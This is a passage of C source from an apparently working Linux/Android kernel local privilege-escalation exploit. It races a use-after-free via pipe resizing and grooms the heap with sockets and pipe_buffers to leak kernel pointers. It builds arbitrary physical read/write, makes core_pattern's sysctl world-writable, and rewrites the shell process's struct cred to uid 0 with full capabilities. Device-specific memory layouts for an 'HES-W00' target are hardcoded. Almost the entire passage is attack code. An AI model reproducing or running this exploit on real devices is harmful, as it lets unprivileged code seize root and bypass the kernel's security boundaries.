        int g = fcntl(uaf_alias_fd, F_GETPIPE_SZ);
        rotate_probes++;
        if (first_gsz < 0) first_gsz = g;
        if (g > 0 && g != PIPE_GROWN_SZ) {
            found = nfresh - 1;
            found_gsz = g;
            break;
        }
    }
    if (found < 0) {
        step_mark(96);
        printf("[STEP9] rotation failed n=%d first_gsz=%d probes=%d\n",
               nfresh, first_gsz, rotate_probes);
        fflush(stdout);
        park_step9_lost();
    }
    step_mark(92);
    /* No syscall that might allocate kmalloc-192 between here and the
     * helper's add_key(). */
    close(fresh[found][1]);
    close(fresh[found][0]);
    step_mark(93);

    pin_cpu(g_step9_parent_cpu);
    __atomic_store_n(&g_s9->started, 0, __ATOMIC_RELAXED);
    __atomic_store_n(&g_s9->done, 0, __ATOMIC_RELAXED);
    __atomic_store_n(&g_s9->go, 1, __ATOMIC_RELEASE);

    long t0 = s9_now_ns();
    int probes = 0, sets = 0, hit = 0, rc = -1, rerr = 0, foreign = 0;
    long t_hit = 0;
    for (;;) {
        errno = 0;
        int g = fcntl(uaf_alias_fd, F_GETPIPE_SZ);
        probes++;
        if (g == (int)(STEP9_MAX_USAGE_MARKER * PAGE_SIZE)) {
            step_mark(94);
            if (!t_hit) t_hit = s9_now_ns() - t0;
            errno = 0;
            int r = fcntl(uaf_alias_fd, F_SETPIPE_SZ, PIPE_GROWN_SZ);
            rerr = errno;
            sets++;
            rc = r;
            if (r == (int)PIPE_GROWN_SZ) { hit = 1; break; }
            if (sets >= 8) break;
        } else if (g > 0 && g != PIPE_GROWN_SZ && g != found_gsz) {
            foreign++;
        }
        if (__atomic_load_n(&g_s9->done, __ATOMIC_ACQUIRE))
            break;
        if (s9_now_ns() - t0 > 1000000L)
            break;
        CPU_RELAX();
    }
    long dt = s9_now_ns() - t0;
    step_mark(hit ? 95 : 97);
    printf("[STEP9] rot=%d first_gsz=%d found_gsz=%d sets=%d hit=%d rc=%d errno=%d probes=%d foreign=%d first_hit_ns=%ld dt_ns=%ld helper_rc=%d helper_errno=%d helper_dt_ns=%ld\n",
           rotate_probes, first_gsz, found_gsz, sets, hit, rc, rerr, probes,
           foreign, t_hit, dt, (int)g_s9->rc, (int)g_s9->err,
           (long)(g_s9->t1 - g_s9->t0));
    fflush(stdout);
    if (!hit) {
        printf("[STEP9] fake-pipe resize missed; parking\n");
        fflush(stdout);
        park_step9_lost();
    }
}

// This allocates an Order-2 page which should land on an skb fragment address
static void reclaim_skb_fragment_with_pipe_buffers(exploit_ctx *ctx) {
    fcntl(ctx->krw_pipe[1], F_SETPIPE_SZ, PIPE_GROW_NUM_BUFFERS * PAGE_SIZE);
}

// Fill a pipe with a buffer so it contains anon_pipe_buf_ops and a page pointers to leak
static void fill_pipe_buffers(exploit_ctx *ctx) {
    write(ctx->krw_pipe[1], "X", 1);
}

// Returns index of socket that reclaimed pipe_buffers
// On success leaks the anon_pipe_buf_ops and a page pointers
static void find_socket_reclaimed_pipe_buffers(exploit_ctx *ctx)
{
    const int MAX_RECLAIM_ATTEMPTS = 50;
    for (int attempt = 0; attempt < MAX_RECLAIM_ATTEMPTS; attempt++) {
        for (int i = 0; i < NUM_SPRAY_SOCKETS; i++) {
            // MSG_PEEK to not free the fragment (which also frees pipe_buffers)
            int nread = recv(ctx->spray_svs[i][0], ctx->readback,
                             sizeof(ctx->readback), MSG_PEEK | MSG_DONTWAIT);
            if (nread <= 0) continue;
            // Check if the fragment is filled with the initial spray pattern
            // meaning this Order-2 page did not reclaim our pipe_buffers
            if (*(uint32_t *)ctx->readback == SPRAY_FILL_U32)
                continue;

            uint64_t maybe_page = *(uint64_t *)(ctx->readback + ctx->pipe_buffer_off_page);
            uint64_t maybe_ops  = *(uint64_t *)(ctx->readback + ctx->pipe_buffer_off_ops);
            if ((maybe_page >> 48) != 0xffff ||
                (maybe_ops  >> 48) != 0xffff) {
                printf("[LEAK] socket %d has junk (0x%lx), skipping\n",
                       i, maybe_page);
                continue;
            }
            // Fill the socket which holds the fragment corresponding krw_pipe pipe_buffers
            ctx->spray_sv[0] = ctx->spray_svs[i][0];
            ctx->spray_sv[1] = ctx->spray_svs[i][1];
            // Leak the pointers so we can build our arbitrary r/w via krw_pipe
            ctx->leaked_page = maybe_page;
            ctx->leaked_ops = maybe_ops;
            printf("[LEAK] socket %d reclaimed the page (attempt %d)\n", i, attempt);
            printf("[LEAK] page=0x%lx ops=0x%lx\n", maybe_page, maybe_ops);
            return;
        }
        reclaim_skb_fragment_with_pipe_buffers(ctx);
    }
    printf("[STEP12] no socket reclaimed the page\n");
    fflush(stdout);
    fail_now(ctx);
}

// Walk the RAM searching for core_pattern ctl_table
static void scan_for_core_pattern_ctl_entry(exploit_ctx *ctx, ctl_entry_hit *hit)
{
    // ctl_table layout:
    //   +0:  const char *procname  (kernel ptr)
    //   +8:  void *data            (kernel ptr)
    //   +16: int maxlen            = 128 (0x80)
    //   +20: umode_t mode          = 0644 (0x01A4)
    const unsigned char ctl_needle[] = {
        0x80, 0x00, 0x00, 0x00,  // maxlen = 128
        0xA4, 0x01               // mode = 0644
    };
    const int ctl_needle_len = sizeof(ctl_needle);
    // Scan 8192 MB in each direction from leaked_page
    const int MAX_PAGES = 8192 * PAGES_IN_MB;

    char pipe_buffers[ORDER_2_PAGE_SIZE];
    char page_dump[PAGE_SIZE];
    uint64_t leaked_page = ctx->leaked_page;
    uint64_t leaked_ops  = ctx->leaked_ops;

    // Start walking backward from the leaked page then forward
    for (int direction = 1; direction >= 0; direction--) {
        for (int page_delta = 1; page_delta <= MAX_PAGES; page_delta++) {
            uint64_t target_page = direction == 0
                ? leaked_page + (uint64_t)page_delta * ctx->struct_page_size
                : leaked_page - (uint64_t)page_delta * ctx->struct_page_size;

            fake_pipe_buffers(ctx, pipe_buffers, sizeof(pipe_buffers),
                              target_page, 0, PAGE_SIZE, leaked_ops,
                              PIPE_BUF_FLAG_CAN_MERGE);
            read_and_free_pipe_buffers(ctx->spray_sv[0], ctx->readback, sizeof(ctx->readback));
            write_pipe_buffers(ctx->spray_sv[1], pipe_buffers, sizeof(pipe_buffers));

            // Read the page except the last byte to prevent the page releasing
            int dumped = read(ctx->krw_pipe[0], page_dump, PAGE_SIZE - 1);
            if (dumped <= 0) {
                if (page_delta % 20000 == 0)
                    printf("[SCAN] %s%d pages (%d MB) [skip]...\n",
                           direction == 0 ? "+" : "-", page_delta, page_delta / PAGES_IN_MB);
                continue;
            }

            for (int i = 16; i <= dumped - ctl_needle_len; i++) {
                if (memcmp(page_dump + i, ctl_needle, ctl_needle_len) != 0)
                    continue;

                uint64_t procname_ptr = *(uint64_t *)(page_dump + i - 16);
                uint64_t data_ptr     = *(uint64_t *)(page_dump + i - 8);
                if ((procname_ptr >> 48) != 0xffff) continue;
                if ((data_ptr >> 48) != 0xffff) continue;

                printf("\n[CTL] found ctl_table at page %s%d offset 0x%x\n",
                       direction == 0 ? "+" : "-", page_delta, i - 16);
                printf("[CTL] procname=0x%lx data=0x%lx maxlen=%d mode=0%o\n",
                       procname_ptr, data_ptr,
                       *(int *)(page_dump + i),
                       *(uint16_t *)(page_dump + i + 4));

                hit->page_delta  = direction == 0 ? page_delta : -page_delta;
                // i is the offset of the ctl_table.maxlen
                hit->mode_offset = i + 4;
                return;
            }

            if (page_delta % 20000 == 0)
                printf("[SCAN] %s%d pages (%d MB)...\n",
                       direction == 0 ? "+" : "-", page_delta, page_delta / PAGES_IN_MB);
        }
        if (direction == 1)
            printf("[SCAN] not found backward, trying forward...\n");
    }

    fail_now(ctx);
}

// Patch core_pattern ctl_table.mode from 0644 to 0666 via pipe write
static void patch_core_pattern_ctl_entry(exploit_ctx *ctx, const ctl_entry_hit *hit)
{
    uint64_t core_pattern_ctl_entry_page =
        ctx->leaked_page + (uint64_t)hit->page_delta * ctx->struct_page_size;

    char pipe_buffers[ORDER_2_PAGE_SIZE];
    fake_pipe_buffers(ctx, pipe_buffers, sizeof(pipe_buffers),
                      core_pattern_ctl_entry_page, hit->mode_offset, 0, ctx->leaked_ops,
                      PIPE_BUF_FLAG_CAN_MERGE);

    read_and_free_pipe_buffers(ctx->spray_sv[0], ctx->readback, sizeof(ctx->readback));
    write_pipe_buffers(ctx->spray_sv[1], pipe_buffers, sizeof(pipe_buffers));

    // Current offset points to core_pattern.mode
    uint16_t new_mode = 0666;  // world-writable
    write(ctx->krw_pipe[1], &new_mode, sizeof(new_mode));
}

/* ── Android privesc: physical scan for our struct cred ───────────── */

/*
 * struct page array base for pfn 0 (VMEMMAP_START).  These are link-time
 * constants per VA_BITS / page-table level and KASLR of the kernel image
 * does not move them (CONFIG_RANDOMIZE_MEMORY does; Android disables it):
 *   arm64 VA_BITS=39:   0xfffffffe00000000
 *   arm64 VA_BITS=48:   0xfffffc0000000000
 *   arm64 VA_BITS=52:   0xffffc00000000000
 *   x86_64 4-level:     0xffffea0000000000
 *   x86_64 5-level:     0xffd4000000000000
 * We pick whichever yields a pfn inside a present RAM range.
 */
static uint64_t g_vmemmap_base;
static uint64_t g_leaked_pfn;

struct phys_range { uint64_t lo, hi; };   /* pfn, [lo, hi) */
static struct phys_range g_ranges[64];
static int g_nranges;

/*
 * /proc/iomem lists every "System RAM" window, which is the only way to
 * know where the direct map stops on x86_64 (32-bit PCI hole).
 */
static bool parse_iomem(void)
{
    FILE *f = fopen("/proc/iomem", "re");
    if (!f)
        return false;

    char line[256];
    int n = 0;
    while (fgets(line, sizeof(line), f) && n < (int)(sizeof(g_ranges)/sizeof(g_ranges[0]))) {
        uint64_t start, end;
        if (sscanf(line, " %lx-%lx : System RAM", &start, &end) != 2)
            continue;
        /* Unprivileged readers get 00000000-00000000 lines (kptr_restrict);
         * those are not real windows -- fall back to /proc/zoneinfo. */
        if (end <= start)
            continue;
        /* iomem ranges are byte addresses and inclusive */
        g_ranges[n].lo = start >> 12;
        g_ranges[n].hi = (end >> 12) + 1;
        n++;
    }
    fclose(f);
    g_nranges = n;
    return n > 0;
}

/*
 * /proc/zoneinfo is readable by the Android shell domain and gives the pfn
 * window of each zone.  On arm64 there are no holes in RAM, so the union
 * is a safe scan window.
 */
static bool parse_zoneinfo(void)
{
    FILE *f = fopen("/proc/zoneinfo", "re");
    if (!f)
        return false;

    char line[256];
    uint64_t start = 0, spanned = 0, present = 0;
    bool in_zone = false;
    int n = 0;
    while (fgets(line, sizeof(line), f) && n < (int)(sizeof(g_ranges)/sizeof(g_ranges[0]))) {
        if (!strncmp(line, "Node ", 5) && strstr(line, ", zone ")) {
            start = spanned = present = 0;
            in_zone = true;
            continue;
        }
        if (!in_zone)
            continue;
        if (sscanf(line, " spanned %lu", &spanned) == 1)
            continue;
        if (sscanf(line, " present %lu", &present) == 1)
            continue;
        if (sscanf(line, " start_pfn: %lu", &start) == 1) {
            if (present > 0 && spanned > 0) {
                g_ranges[n].lo = start;
                g_ranges[n].hi = start + (present < spanned ? present : spanned);
                n++;
            }
            in_zone = false;
        }
    }
    fclose(f);
    g_nranges = n;
    return n > 0;
}

/* Honor HES-W00 (12 GiB) physical System RAM windows from /proc/iomem.
 * Unprivileged shell cannot read /proc/iomem, and /proc/zoneinfo only gives
 * start_pfn + present count, which hides the 30 GiB hole between low RAM
 * (2-4 GiB) and high RAM (34-44 GiB).  These windows are fixed hardware
 * layout; the high windows are listed first so the scan visits them before
 * the small low windows. */
static bool load_hes_ram_ranges(void)
{
    static const uint64_t ram[][2] = {
        { 0x880000000ULL, 0x8af8fdfffULL }, /* 761 MB */
        { 0x8c0000000ULL, 0xaffdfefffULL }, /* 9.2 GiB */
        { 0x8b0000000ULL, 0x8b98fffffULL }, /* 153 MB */
        { 0x8b9b00000ULL, 0x8bb8fffffULL }, /* 30 MB */
        { 0x81960000ULL,  0x819fffffULL },
        { 0x81a60000ULL,  0x81bfffffULL },
        { 0x81cf4000ULL,  0x81cfffffULL },
        { 0x82478000ULL,  0x8249ffffULL },
        { 0x82600000ULL,  0x826fffffULL },
        { 0x82800000ULL,  0x9957ffffULL },
        { 0x9959c000ULL,  0x995fffffULL },
        { 0x9ce80000ULL,  0x9fc7ffffULL },
        { 0x9ffe0000ULL,  0xa004ffffULL },
        { 0xa0c50000ULL,  0xa137ffffULL },
        { 0xa9d80000ULL,  0xc3dcffffULL },
        { 0xc4800000ULL,  0xd77fffffULL },
        { 0xd79c0000ULL,  0xd79fffffULL },
        { 0xd7c00000ULL,  0xd7ffffffULL },
        { 0xdb2a0000ULL,  0xff2fffffULL },
        { 0xff701000ULL,  0xff7fffffULL },
    };
    int n = (int)(sizeof(ram) / sizeof(ram[0]));
    if (n > (int)(sizeof(g_ranges) / sizeof(g_ranges[0])))
        n = (int)(sizeof(g_ranges) / sizeof(g_ranges[0]));
    for (int i = 0; i < n; i++) {
        g_ranges[i].lo = ram[i][0] >> 12;
        g_ranges[i].hi = (ram[i][1] >> 12) + 1;
    }
    g_nranges = n;
    return n > 0;
}

static bool read_phys_ranges(void)
{
    /* Prefer iomem when readable (root); else the fixed HES-W00 table; else
     * the zoneinfo approximation. */
    if (parse_iomem())
        return true;
    if (load_hes_ram_ranges())
        return true;
    return parse_zoneinfo();
}

static bool pfn_in_ram(uint64_t pfn)
{
    for (int i = 0; i < g_nranges; i++)
        if (pfn >= g_ranges[i].lo && pfn < g_ranges[i].hi)
            return true;
    return false;
}

static bool resolve_vmemmap_base(exploit_ctx *ctx)
{
    uint64_t bases[8];
    int nb = 0;
    /* On arm64 SPARSEMEM_VMEMMAP, vmemmap (pfn 0) is VMEMMAP_START minus
     * (memstart_addr >> PAGE_SHIFT) struct pages.  HES-W00 has VA_BITS=39,
     * 4K pages, sizeof(struct page)=64 and memstart_addr=0x80000000, giving
     * base 0xfffffffebe000000.  Keep the other layouts as fallbacks. */
    uint64_t hes_base = HES_VMEMMAP_START -
        ((HES_MEMSTART_ADDR >> 12) * (uint64_t)ctx->struct_page_size);
    bases[nb++] = hes_base;
    bases[nb++] = 0xfffffffec0000000ULL; /* arm64 VA_BITS=39, memstart=0 */
    bases[nb++] = 0xfffffffe00000000ULL;
    bases[nb++] = 0xfffffc0000000000ULL;
    bases[nb++] = 0xffffc00000000000ULL;
    bases[nb++] = 0xffffea0000000000ULL;
    bases[nb++] = 0xffd4000000000000ULL;

    for (int i = 0; i < nb; i++) {
        if (ctx->leaked_page < bases[i])
            continue;
        uint64_t diff = ctx->leaked_page - bases[i];
        if (diff % ctx->struct_page_size)
            continue;
        uint64_t pfn = diff / ctx->struct_page_size;
        if (g_nranges > 0) {
            if (!pfn_in_ram(pfn))
                continue;
        } else if (pfn >= (1ULL << 24)) {
            continue;
        }
        g_vmemmap_base = bases[i];
        g_leaked_pfn = pfn;
        return true;
    }
    return false;
}

/* Read physical page pfn into page_dump; returns bytes copied or <= 0. */
static int read_phys_pfn(exploit_ctx *ctx, uint64_t pfn, char *page_dump)
{
    char pipe_buffers[ORDER_2_PAGE_SIZE];
    uint64_t target_page = g_vmemmap_base + pfn * ctx->struct_page_size;

    fake_pipe_buffers(ctx, pipe_buffers, sizeof(pipe_buffers),
                      target_page, 0, PAGE_SIZE, ctx->leaked_ops,
                      PIPE_BUF_FLAG_CAN_MERGE);
    read_and_free_pipe_buffers(ctx->spray_sv[0], ctx->readback, sizeof(ctx->readback));
    write_pipe_buffers(ctx->spray_sv[1], pipe_buffers, sizeof(pipe_buffers));
    return read(ctx->krw_pipe[0], page_dump, PAGE_SIZE - 1);
}

/* Write len bytes at byte offset off inside physical page pfn. */
static void write_phys_pfn(exploit_ctx *ctx, uint64_t pfn, uint32_t off,
                           const void *buf, uint32_t len)
{
    char pipe_buffers[ORDER_2_PAGE_SIZE];
    uint64_t target_page = g_vmemmap_base + pfn * ctx->struct_page_size;

    fake_pipe_buffers(ctx, pipe_buffers, sizeof(pipe_buffers),
                      target_page, off, 0, ctx->leaked_ops,
                      PIPE_BUF_FLAG_CAN_MERGE);
    read_and_free_pipe_buffers(ctx->spray_sv[0], ctx->readback, sizeof(ctx->readback));
    write_pipe_buffers(ctx->spray_sv[1], pipe_buffers, sizeof(pipe_buffers));
    write(ctx->krw_pipe[1], buf, len);
}

struct cred_cap_hdr { uint32_t version; int pid; };
struct cred_cap_data { uint32_t effective, permitted, inheritable; };
#define CRED_CAP_VERSION_3 0x20080522U

/* Force a fresh cred for this process via capset() (all-zero caps are a
 * permitted subset of the shell's), while tracing kmem_cache_alloc.  The raw
 * trace event for prepare_creds+0x2c carries the freshly committed cred's
 * direct-map address, so Step 13 does not have to scan physical RAM. */
static uint64_t capture_cred_addr(void)
{
    int self = getpid();
    uint64_t best = 0;

    for (int attempt = 0; attempt < 3 && !best; attempt++) {
        void *rss = mmap(NULL, 16 * PAGE_SIZE, PROT_READ | PROT_WRITE,
                         MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
        tfs_begin_event("kmem_cache_alloc");
        /* enable_event is a soft trigger: kmem_cache_alloc stays
         * SOFT_DISABLED until an rss_stat event fires.  Fault fresh anon
         * pages so rss_stat fires now, then call capset while armed. */
        if (rss != MAP_FAILED) {
            volatile char *rp = (volatile char *)rss;
            for (int i = 0; i < 16; i++)
                rp[i * PAGE_SIZE] = (char)(i + 1);
        }
        struct cred_cap_hdr hdr = { CRED_CAP_VERSION_3, 0 };
        struct cred_cap_data data[2] = { {0, 0, 0}, {0, 0, 0} };
        errno = 0;
        long rc = syscall(SYS_capset, &hdr, data);
        int rerr = errno;
        tfs_end_event("kmem_cache_alloc");
        if (rss != MAP_FAILED)
            munmap(rss, 16 * PAGE_SIZE);
        printf("[CRED] capset rc=%ld errno=%d events=%d\n", rc, rerr, g_tfs_nev);
        for (int i = 0; i < g_tfs_nev; i++) {
            struct tfs_evt *e = &g_tfs_ev[i];
            if (e->pid != self)
                continue;
            if (e->req != 184 || e->alloc != 192)
                continue;
            if ((e->cs & CS_LOW_MASK) !=
                (LINK_PREPARE_CREDS_CS & CS_LOW_MASK))
                continue;
            printf("[CRED] cred alloc ev type=%u pid=%d cs=0x%llx ptr=0x%llx\n",
                   e->type, e->pid, (unsigned long long)e->cs,
                   (unsigned long long)e->ptr);
            best = e->ptr;
        }
        if (!best) {
            int shown = 0;
            for (int i = 0; i < g_tfs_nev && shown < 8; i++) {
                struct tfs_evt *e = &g_tfs_ev[i];
                printf("[CRED] ev type=%u pid=%d cs=0x%llx ptr=0x%llx req=%llu alloc=%llu\n",
                       e->type, e->pid, (unsigned long long)e->cs,
                       (unsigned long long)e->ptr,
                       (unsigned long long)e->req,
                       (unsigned long long)e->alloc);
                shown++;
            }
            if (rc != 0)
                printf("[CRED] capset failed; cannot allocate a fresh cred\n");
        }
        fflush(stdout);
    }
    return best;
}

/* cred is a direct-map object: __lm_to_phys(va) = va - PAGE_OFFSET +
 * memstart_addr.  Patch its uid/gid/cap block in place. */
static bool patch_cred_by_va(exploit_ctx *ctx, uint64_t cred_va)
{
    if (cred_va < HES_PAGE_OFFSET || (cred_va >> 48) != 0xffffULL) {
        printf("[CRED] implausible cred va 0x%lx\n", (unsigned long)cred_va);
        return false;
    }
    uint64_t pfn = ((cred_va - HES_PAGE_OFFSET) >> 12) +
                   (HES_MEMSTART_ADDR >> 12);
    uint32_t off = (uint32_t)(cred_va & 0xfff);
    if (!pfn_in_ram(pfn)) {
        printf("[CRED] cred pfn=0x%lx outside RAM windows\n",
               (unsigned long)pfn);
        return false;
    }
    printf("[CRED] cred va=0x%lx -> pfn=0x%lx off=0x%x\n",
           (unsigned long)cred_va, (unsigned long)pfn, off);

    char page_dump[PAGE_SIZE];
    memset(page_dump, 0, sizeof(page_dump));
    int dumped = read_phys_pfn(ctx, pfn, page_dump);
    printf("[CRED] cred read back n=%d\n", dumped);
    if (dumped <= 0 || off + 0x58 > (uint32_t)dumped) {
        printf("[CRED] cred read short (off=0x%x n=%d)\n", off, dumped);
        return false;
    }

    uint64_t usage = 0;
    memcpy(&usage, page_dump + off, sizeof(usage));
    const uint32_t *ids = (const uint32_t *)(page_dump + off + 8);
    printf("[CRED] usage=%lu ids=%u,%u,%u,%u,%u,%u,%u,%u\n",
           (unsigned long)usage, ids[0], ids[1], ids[2], ids[3],
           ids[4], ids[5], ids[6], ids[7]);
    for (int i = 0; i < 8; i++) {
        if (ids[i] != 2000) {
            printf("[CRED] cred uid block is not 2000, refusing to patch\n");
            return false;
        }
    }

    const uint64_t capmask = 0x000001ffffffffffULL; /* CAP_LAST_CAP == 40 */
    const uint64_t zero = 0;
    char patch[0x58];
    memcpy(patch, page_dump + off, sizeof(patch));
    memset(patch + 8, 0, 32);              /* uid..fsgid = 0 */
    memcpy(patch + 0x30, &zero, 8);        /* cap_inheritable */
    memcpy(patch + 0x38, &capmask, 8);     /* cap_permitted */
    memcpy(patch + 0x40, &capmask, 8);     /* cap_effective */
    memcpy(patch + 0x48, &capmask, 8);     /* cap_bset */
    memcpy(patch + 0x50, &zero, 8);        /* cap_ambient */
    printf("[CRED] writing cred patch pfn=0x%lx off=0x%x len=%zu\n",
           (unsigned long)pfn, off, sizeof(patch));
    fflush(stdout);
    write_phys_pfn(ctx, pfn, off, patch, sizeof(patch));
    printf("[CRED] cred patch done: uid=%d euid=%d gid=%d\n",
           getuid(), geteuid(), getgid());
    fflush(stdout);

    if (getuid() == 0 || geteuid() == 0) {
        struct cred_cap_hdr hdr = { CRED_CAP_VERSION_3, 0 };
        struct cred_cap_data data[2] = { {0, 0, 0}, {0, 0, 0} };
        long grc = syscall(SYS_capget, &hdr, data);
        printf("[CRED] capget rc=%ld effective=0x%08x%08x permitted=0x%08x%08x\n",
               grc, data[1].effective, data[0].effective,
               data[1].permitted, data[0].permitted);
        fflush(stdout);
        return true;
    }
    return false;
}

/*
 * struct cred layout, 6.1 (RANDSTRUCT off).  The uid block is always eight
 * 4-byte ids followed by securebits and the five kernel_cap_t, so the
 * capabilities are at uid+44/+52/+60/+68 on every kernel.
 *
 * What differs is `usage` in front of uid:
 *   upstream / lab x86 + arm64: atomic_long_t usage (8 bytes), uid@8
 *   Android GKI (lynx BTF):     atomic_t usage (4 bytes),      uid@4
 * So do not derive the offsets from the architecture: locate the uid block,
 * then patch relative to it and sanity-check whichever usage word is
 * actually there (the 8-byte one, or the 4-byte one immediately before uid).
 */
static bool patch_creds_in_page(exploit_ctx *ctx, uint64_t pfn,
                                const char *page_dump, int dumped, int *found)
{
    const uint32_t shell_uid = 2000;
    const uint64_t capmask = 0x000001ffffffffffULL; /* CAP_LAST_CAP == 40 */

    for (int i = 8; i + 96 <= dumped; i += 4) {
        const uint32_t *p = (const uint32_t *)(page_dump + i);
        if (p[0] != shell_uid || p[1] != shell_uid ||
            p[2] != shell_uid || p[3] != shell_uid ||
            p[4] != shell_uid || p[5] != shell_uid ||
            p[6] != shell_uid || p[7] != shell_uid)
            continue;

        /* Either usage flavour has to look like a live refcount. */
        uint64_t usage;
        uint32_t usage32;
        memcpy(&usage, page_dump + i - 8, sizeof(usage));
        memcpy(&usage32, page_dump + i - 4, sizeof(usage32));
        bool ok64 = (usage > 0 && usage <= 0x100000);
        bool ok32 = (usage32 > 0 && usage32 <= 0x100000);
        if (!ok64 && !ok32)
            continue;

        printf("\n[CRED] candidate pfn=0x%lx offset 0x%x usage=%lu/%u\n",
               (unsigned long)pfn, i, (unsigned long)usage, usage32);
        fflush(stdout);

        /* Patch is relative to the uid block (patch+8), so it is the same
         * for a 4-byte and an 8-byte `usage`; the word copied there is
         * left untouched. */
        char patch[104];
        memcpy(patch, page_dump + i - 8, sizeof(patch));
        memset(patch + 8, 0, 32);                 /* uid..fsgid = 0 */
        memcpy(patch + 8 + 40, &capmask, 8);      /* cap_inheritable (6.12 z890797) */
        memcpy(patch + 8 + 48, &capmask, 8);      /* cap_permitted */
        memcpy(patch + 8 + 56, &capmask, 8);      /* cap_effective */
        memcpy(patch + 8 + 64, &capmask, 8);      /* cap_bset */
        memcpy(patch + 8 + 72, &capmask, 8);      /* cap_ambient */
        printf("[CRED] writing pfn=0x%lx off=0x%x len=%zu\n",
               (unsigned long)pfn, i - 8, sizeof(patch));
        fflush(stdout);
        write_phys_pfn(ctx, pfn, (uint32_t)(i - 8), patch, sizeof(patch));
        printf("[CRED] write done; uid=%d euid=%d\n", getuid(), geteuid());
        fflush(stdout);
        (*found)++;

        if (getuid() == 0 || geteuid() == 0) {
            printf("[CRED] current uid=%d euid=%d gid=%d\n",
                   getuid(), geteuid(), getgid());
            return true;
        }
    }
    return false;
}

static int g_scanned_pages;

static bool scan_range_outward(exploit_ctx *ctx, uint64_t lo, uint64_t hi,
                               uint64_t origin, int *found)
{
    char page_dump[PAGE_SIZE];
    uint64_t left  = origin > lo ? origin - lo : 0;
    uint64_t right = hi - origin - 1;

    for (uint64_t d = 1; d <= left || d <= right; d++) {
        uint64_t pfns[2];
        int n = 0;
        if (d <= left)
            pfns[n++] = origin - d;
        if (d <= right)
            pfns[n++] = origin + d;

        for (int k = 0; k < n; k++) {
            int dumped = read_phys_pfn(ctx, pfns[k], page_dump);
            g_scanned_pages++;
            if (dumped > 0 &&
                patch_creds_in_page(ctx, pfns[k], page_dump, dumped, found))
                return true;
        }

        if ((g_scanned_pages & 0x3ff) == 0) {
            printf("[CRED] scanned %d pages (%d MB), patched=%d\n",
                   g_scanned_pages, g_scanned_pages / PAGES_IN_MB, *found);
            fflush(stdout);
        }
    }
    return false;
}

/*
 * Walk the present RAM ranges (nearest to the leaked page first) looking
 * for a struct cred whose uid..fsgid are all 2000 (Android shell) and
 * patch it to uid 0 with full capabilities.  With INIT_ON_FREE off this is
 * the project's "real cred" path: same process keeps running, only its
 * credentials change.
 */
static bool scan_and_patch_cred(exploit_ctx *ctx)
{
    if (!read_phys_ranges()) {
        printf("[CRED] no RAM ranges (no /proc/iomem, no /proc/zoneinfo)\n");
        /* Fall back to a small window around the leak. */
        g_ranges[0].lo = 0;
        g_ranges[0].hi = (1ULL << 24);
        g_nranges = 1;
    }

    if (!resolve_vmemmap_base(ctx)) {
        printf("[CRED] cannot resolve vmemmap base (leaked_page=0x%lx)\n",
               (unsigned long)ctx->leaked_page);
        return false;
    }

    printf("[CRED] vmemmap=0x%lx leaked_pfn=0x%lx ranges=%d\n",
           (unsigned long)g_vmemmap_base, (unsigned long)g_leaked_pfn, g_nranges);
    for (int i = 0; i < g_nranges; i++)
        printf("[CRED]  ram [0x%lx,0x%lx) = %lu MB\n",
               (unsigned long)g_ranges[i].lo, (unsigned long)g_ranges[i].hi,
               (unsigned long)((g_ranges[i].hi - g_ranges[i].lo) / PAGES_IN_MB));
    fflush(stdout);

    /* Keep the order-2 page free/realloc dance on a quiet CPU so another task
     * cannot steal krw_pipe->bufs between the socket read and write. */
    pin_cpu(7);

    /* Sanity check the arbitrary read: the leaked pfn is krw_pipe's data page,
     * which Step 11 filled with the single byte 'X'. */
    {
        char self_page[PAGE_SIZE];
        memset(self_page, 0, sizeof self_page);
        int sn = read_phys_pfn(ctx, g_leaked_pfn, self_page);
        printf("[CRED] self-read pfn=0x%lx n=%d bytes=%02x %02x %02x %02x %02x %02x %02x %02x\n",
               (unsigned long)g_leaked_pfn, sn,
               (unsigned char)self_page[0], (unsigned char)self_page[1],
               (unsigned char)self_page[2], (unsigned char)self_page[3],
               (unsigned char)self_page[4], (unsigned char)self_page[5],
               (unsigned char)self_page[6], (unsigned char)self_page[7]);
        fflush(stdout);
    }

    /* Preferred path: force a fresh cred via capset() under kmem_cache_alloc
     * tracing, then patch that exact object.  This avoids the fragile
     * multi-million-page free/realloc dance in the physical scan. */
    {
        uint64_t cred_va = capture_cred_addr();
        if (cred_va) {
            printf("[CRED] captured current cred va=0x%lx\n",
                   (unsigned long)cred_va);
            fflush(stdout);
            if (patch_cred_by_va(ctx, cred_va))
                return true;
            printf("[CRED] direct cred patch failed, falling back to scan\n");
            fflush(stdout);
        } else {
            printf("[CRED] cred address capture failed, falling back to scan\n");
            fflush(stdout);
        }
    }

    int found = 0;

    /* Fallback scan.  cred slab pages are normally in the low 2-4 GiB RAM
     * windows, so try those first; the big high window containing the leaked
     * pipe page is scanned last. */
    for (int pass = 0; pass < 2; pass++) {
        for (int i = 0; i < g_nranges; i++) {
            if (g_ranges[i].lo >= g_ranges[i].hi)
                continue;
            bool is_low = g_ranges[i].hi <= 0x100000ULL; /* below 4 GiB */
            if (pass == 0 && !is_low)
                continue;
            if (pass == 1 && is_low)
                continue;
            bool has_leak = g_leaked_pfn >= g_ranges[i].lo &&
                            g_leaked_pfn < g_ranges[i].hi;
            uint64_t origin;
            if (has_leak && pass == 1)
                origin = g_leaked_pfn;
            else if (g_leaked_pfn < g_ranges[i].lo)
                origin = g_ranges[i].lo;
            else
                origin = g_ranges[i].hi - 1;
            if (scan_range_outward(ctx, g_ranges[i].lo, g_ranges[i].hi,
                                   origin, &found))
                return true;
        }
    }

    printf("[CRED] done, scanned=%d pages, patched=%d, uid=%d\n",
           g_scanned_pages, found, getuid());
    return getuid() == 0;
}

static int storm_bench(void)
{
    pin_cpu(1);
    setup_nofile_limit(NOFILE_LIMIT);

    struct { int count; long step; } cfgs[] = {
        {   0,    0 }, { 700, 500 }, { 1400, 500 }, { 2800, 500 },
        { 700, 250 }, { 1400, 250 }, { 2100, 250 }, { 700, 100 },
        { 1400, 100 },
    };

    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) < 0) return 1;
    int efds[253];
    for (int i = 0; i < 253; i++) efds[i] = eventfd(0, EFD_NONBLOCK);
    if (send_fds(sv[1], efds, 253) < 0) return 1;
    printf("[BENCH] sent 253 fds\n");

    for (unsigned c = 0; c < sizeof(cfgs)/sizeof(cfgs[0]); c++) {
        struct timespec base;
        clock_gettime(CLOCK_MONOTONIC, &base);
        timespec_add_ns(&base, 100000000L); /* +100 ms */

